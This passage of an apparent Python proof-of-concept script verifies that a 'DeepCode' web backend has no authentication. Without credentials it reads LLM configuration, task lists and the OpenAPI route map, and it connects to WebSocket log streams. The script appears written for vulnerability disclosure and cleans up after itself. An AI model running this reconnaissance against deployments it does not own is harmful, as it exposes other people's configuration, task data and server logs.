            version_source = "AST parse of __init__.py"
    check(
        "Dynamically read package version as 1.2.0",
        version == "1.2.0",
        "version=%s (%s)" % (version, version_source or "not read"),
    )

    requested = state.get("requested_url")
    force_start = os.environ.get("DEEPCODE_POC_FORCE_START", "").strip() == "1"

    if requested:
        state["base_url"] = requested
        state["external"] = True
        reachable = wait_health(requested, 10)
        check("Backend service reachable (specified address)", reachable, requested)
    elif not force_start and probe_deepcode("http://127.0.0.1:8000", timeout=2.5):
        state["base_url"] = "http://127.0.0.1:8000"
        state["external"] = True
        check("Backend service reachable (reusing a running instance)", True, "127.0.0.1:8000")
    elif not server_python or not layout.get("backend_dir"):
        check("Backend service reachable (auto-start)", False, "missing backend directory or interpreter; cannot start")
    else:
        ok, detail = start_backend(state, server_python, 8000)
        check("Backend service reachable (auto-start)", ok, detail)

    target_ok = bool(state.get("base_url")) and probe_deepcode(
        state["base_url"], timeout=5
    )
    check(
        "Target confirmed as the DeepCode New UI API",
        target_ok,
        "OpenAPI title = DeepCode New UI API",
    )


def run_baseline(state):
    section("[STEP 1] Baseline: unknown resources return business 404; invalid credentials are completely ignored")
    base = state.get("base_url")

    if not base:
        check("Baseline: unknown task_id returns business 404 (not 401/403)", False, "service unreachable")
        check("Baseline: credential-free config read returns 200", False, "service unreachable")
        check("Baseline: invalid Authorization/Cookie completely ignored (identical responses)", False, "service unreachable")
        return

    random_task = str(uuid.uuid4())
    status, data = http_json(base, "/api/v1/workflows/status/%s" % random_task)
    detail = data.get("detail") if isinstance(data, dict) else None
    check(
        "Baseline: unknown task_id returns business 404 (not 401/403)",
        status == 404 and detail == "Task not found",
        "HTTP %s, detail=%r" % (status, detail),
    )

    status_a, body_a = http_get(base, "/api/v1/config/settings")
    data_a = decode_json(body_a)
    check(
        "Baseline: credential-free config read returns 200",
        status_a == 200 and isinstance(data_a, dict),
        "HTTP %s" % status_a,
    )

    status_b, body_b = http_get(
        base,
        "/api/v1/config/settings",
        headers={
            "Authorization": "Bearer invalid-token-poc",
            "Cookie": "session=invalid",
            "X-API-Key": "invalid",
        },
    )
    data_b = decode_json(body_b)
    same = (
        status_a == 200
        and status_b == 200
        and isinstance(data_a, dict)
        and data_a == data_b
    )
    check(
        "Baseline: invalid Authorization/Cookie completely ignored (identical responses)",
        same,
        "forged-credential and credential-free responses are field-by-field identical" if same else "HTTP %s vs %s" % (status_a, status_b),
    )


def run_config(state):
    section("[STEP 2] Credential-free read of the real LLM configuration")
    base = state.get("base_url")

    if not base:
        for name in (
            "config provider matches on-disk mcp_agent.config.yaml",
            "config models match on-disk mcp_agent.config.yaml",
            "llm-providers returns the full provider configuration",
            "available_providers is a list (API-key existence side channel)",
        ):
            check(name, False, "service unreachable")
        return

    status, data = http_json(base, "/api/v1/config/settings")
    provider = data.get("llm_provider") if isinstance(data, dict) else None
    models = data.get("models") if isinstance(data, dict) else None

    config = None
    if state.get("project_root"):
        config = parse_model_config(Path(state["project_root"]) / "mcp_agent.config.yaml")

    config_provider = config["provider"] if config else None
    check(
        "config provider matches on-disk mcp_agent.config.yaml",
        bool(config) and provider == config_provider,
        "returned=%r config=%r" % (provider, config_provider),
    )

    config_models = config["models"] if config else None
    check(
        "config models match on-disk mcp_agent.config.yaml",
        bool(config) and isinstance(models, dict) and models == config_models,
        "returned=%r config=%r" % (models, config_models),
    )

    status2, data2 = http_json(base, "/api/v1/config/llm-providers")
    required = ("llm_provider", "available_providers", "models", "indexing_enabled")
    fields_ok = isinstance(data2, dict) and all(key in data2 for key in required)
    check(
        "llm-providers returns the full provider configuration",
        status2 == 200 and fields_ok,
        "HTTP %s, fields=%s" % (status2, "complete" if fields_ok else "missing"),
    )

    available = data2.get("available_providers") if isinstance(data2, dict) else None
    check(
        "available_providers is a list (API-key existence side channel)",
        isinstance(available, list),
        "available_providers=%r" % (available,),
    )


def run_tasks_and_files(state):
    section("[STEP 3] Credential-free enumeration of tasks and file endpoints")
    base = state.get("base_url")

    if not base:
        for name in (
            "workflows/active returns task list without credentials",
            "workflows/recent returns task list without credentials (incl. result/error)",
            "files/info returns business 404 (no authentication gate on file endpoints)",
        ):
            check(name, False, "service unreachable")
        return

    status, data = http_json(base, "/api/v1/workflows/active")
    check(
        "workflows/active returns task list without credentials",
        status == 200 and isinstance(data, dict) and isinstance(data.get("tasks"), list),
        "HTTP %s" % status,
    )

    status, data = http_json(base, "/api/v1/workflows/recent")
    check(
        "workflows/recent returns task list without credentials (incl. result/error)",
        status == 200 and isinstance(data, dict) and isinstance(data.get("tasks"), list),
        "HTTP %s" % status,
    )

    status, data = http_json(base, "/api/v1/files/info/%s" % uuid.uuid4())
    detail = data.get("detail") if isinstance(data, dict) else None
    check(
        "files/info returns business 404 (no authentication gate on file endpoints)",
        status == 404 and detail == "File not found",
        "HTTP %s, detail=%r" % (status, detail),
    )


def run_api_surface(state):
    section("[STEP 4] Credential-free retrieval of the full API surface")
    base = state.get("base_url")

    if not base:
        for name in (
            "openapi.json readable without credentials",
            "exposes 18 business REST routes",
            "sensitive operation routes present (cancel/delete/llm-provider/upload)",
        ):
            check(name, False, "service unreachable")
        return

    status, data = http_json(base, "/openapi.json")
    check(
        "openapi.json readable without credentials",
        status == 200 and isinstance(data, dict),
        "HTTP %s" % status,
    )

    paths = data.get("paths", {}) if isinstance(data, dict) else {}
    api_paths = [path for path in paths if path.startswith("/api/")]
    check(
        "exposes 18 business REST routes",
        len(api_paths) == 18,
        "count=%d" % len(api_paths),
    )

    sensitive = [
        ("/api/v1/workflows/cancel/{task_id}", "post"),
        ("/api/v1/files/delete/{file_id}", "delete"),
        ("/api/v1/config/llm-provider", "put"),
        ("/api/v1/files/upload", "post"),
    ]
    missing = []
    for path, method in sensitive:
        if method not in (paths.get(path) or {}):
            missing.append("%s %s" % (method.upper(), path))
    check(
        "sensitive operation routes present (cancel/delete/llm-provider/upload)",
        not missing,
        "4/4 present" if not missing else "missing: " + ", ".join(missing),
    )


def run_websockets(state):
    section("[STEP 5] WebSocket zero-authentication handshakes and real-time log disclosure")
    base = state.get("base_url")

    if not base:
        for name in (
            "WS /ws/logs credential-free handshake succeeds (101 + Accept validation)",
            "WS /ws/logs receives real server logs",
            "WS log content matches newest *.jsonl on disk (evidence authenticity)",
            "arbitrary session_id handshake succeeds (session_id is not access control)",
            "arbitrary session_id also receives the log stream",
            "WS /ws/workflow credential-free handshake and returns Task not found",
            "WS /ws/code-stream credential-free handshake and returns Task not found",
        ):
            check(name, False, "service unreachable")
        return

    host, port, use_tls = split_base(base)
    logs_dir = Path(state["project_root"]) / "logs" if state.get("project_root") else None

    # On a fresh deployment with an empty logs directory, place a neutral log fixture so the log stream can be verified
    state["fixture"] = ensure_log_fixture(state.get("project_root"), state)

    # --- /ws/logs: credential-free handshake + real log stream ---
    try:
        ws_logs = make_ws(state, host, port, "/ws/logs/poc_session", use_tls=use_tls)
        handshake_ok = safe_handshake(ws_logs)
    except Exception:
        ws_logs = None
        handshake_ok = False
    status_text = ws_logs.status_line if ws_logs is not None else "connection failed"
    check(
        "WS /ws/logs credential-free handshake succeeds (101 + Accept validation)",
        handshake_ok,
        status_text,
    )

    messages = []
    if handshake_ok:
        messages = collect_ws_json(ws_logs, max_messages=10, timeout=5)
    check(
        "WS /ws/logs receives real server logs",
        len(messages) >= 1,
        "count=%d" % len(messages),
    )

    matched, match_detail = match_log_entries(messages, logs_dir)
    check(
        "WS log content matches newest *.jsonl on disk (evidence authenticity)",
        matched,
        match_detail,
    )

    # --- arbitrary session_id works identically ---
    arbitrary_session = str(uuid.uuid4())
    try:
        ws_logs2 = make_ws(
            state, host, port, "/ws/logs/%s" % arbitrary_session, use_tls=use_tls
        )
        handshake2 = safe_handshake(ws_logs2)
    except Exception:
        ws_logs2 = None
        handshake2 = False
    check(
        "arbitrary session_id handshake succeeds (session_id is not access control)",
        handshake2,
        ws_logs2.status_line if ws_logs2 is not None else "connection failed",
    )

    messages2 = []
    if handshake2:
        messages2 = collect_ws_json(ws_logs2, max_messages=1, timeout=5)
    check(
        "arbitrary session_id also receives the log stream",
        len(messages2) >= 1,
        "count=%d" % len(messages2),
    )

    # --- /ws/workflow: credential-free handshake + business error (accept first, decide later) ---
    random_task = str(uuid.uuid4())
    try:
        ws_workflow = make_ws(
            state, host, port, "/ws/workflow/%s" % random_task, use_tls=use_tls
        )
        handshake_wf = safe_handshake(ws_workflow)
    except Exception:
        ws_workflow = None
        handshake_wf = False
    payload = collect_first_json(ws_workflow, 5) if handshake_wf else None
    error_value = payload.get("error") if isinstance(payload, dict) else None
    check(
        "WS /ws/workflow credential-free handshake and returns Task not found",
        handshake_wf and error_value == "Task not found",
        "handshake=%s, error=%r" % (handshake_wf, error_value),
    )

    # --- /ws/code-stream: credential-free handshake + business error ---
    random_task2 = str(uuid.uuid4())
    try:
        ws_code = make_ws(
            state, host, port, "/ws/code-stream/%s" % random_task2, use_tls=use_tls
        )
        handshake_code = safe_handshake(ws_code)
    except Exception:
        ws_code = None
        handshake_code = False
    payload2 = collect_first_json(ws_code, 5) if handshake_code else None
    error_value2 = payload2.get("error") if isinstance(payload2, dict) else None
    check(
        "WS /ws/code-stream credential-free handshake and returns Task not found",
        handshake_code and error_value2 == "Task not found",
        "handshake=%s, error=%r" % (handshake_code, error_value2),
    )


def run_cleanup_checks(state, cleanup_info):
    section("[STEP 6] Cleanup and rollback")
    check(
        "All WebSocket connections closed",
        cleanup_info.get("ws_closed", False),
        "connections=%d" % len(state.get("ws_clients", [])),
    )
    check(
        "Environment rolled back (self-started instance stopped / external instance unaffected)",
        cleanup_info.get("server_state_ok", False),
        cleanup_info.get("server_detail", ""),
    )
    check(
        "No test artifacts left behind (temp dir / log fixture / uploads)",
        cleanup_info.get("artifacts_ok", False),
        cleanup_info.get("artifacts_detail", ""),
    )


# ============================================================
# Main flow
# ============================================================


def main():
    banner()

    state = {
        "layout": {},
        "project_root": None,
        "server_python": None,
        "base_url": None,
        "requested_url": parse_base_url_arg(),
        "external": False,
        "started_by_us": False,
        "server_proc": None,
        "server_log_fh": None,
        "server_log_path": None,
        "started_port": None,
        "uploads_dir": None,
        "uploads_preexisting": True,
        "ws_clients": [],
        "fixture": None,
        "fixture_logs_created": None,
        "temp_dir": tempfile.mkdtemp(prefix="poc_deepcode_"),
    }

    cleanup_info = {}
    try:
        run_preflight(state)
        run_baseline(state)
        run_config(state)
        run_tasks_and_files(state)
        run_api_surface(state)
        run_websockets(state)
    except Exception as exc:
        check(
            "Flow not interrupted by an exception",
            False,
            "%s: %s" % (type(exc).__name__, exc),
        )
    finally:
        cleanup_info = cleanup(state)

    run_cleanup_checks(state, cleanup_info)

    print()
    print(C["cyan"] + "=" * 74 + C["reset"])
    print(f"{C['cyan']}  Result: {PASSED} passed / {FAILED} failed{C['reset']}")
    print(C["cyan"] + "=" * 74 + C["reset"])
    if FAILED == 0:
        print(
            f"  {C['green']}*** Vulnerability confirmed: the DeepCode new_ui backend has no authentication control; "
            f"credential-free access reads configuration/tasks/logs and connects to all WebSockets ***{C['reset']}"
        )
        return 0
    print(f"  {C['red']}*** Verification failed: some steps did not pass ***{C['reset']}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
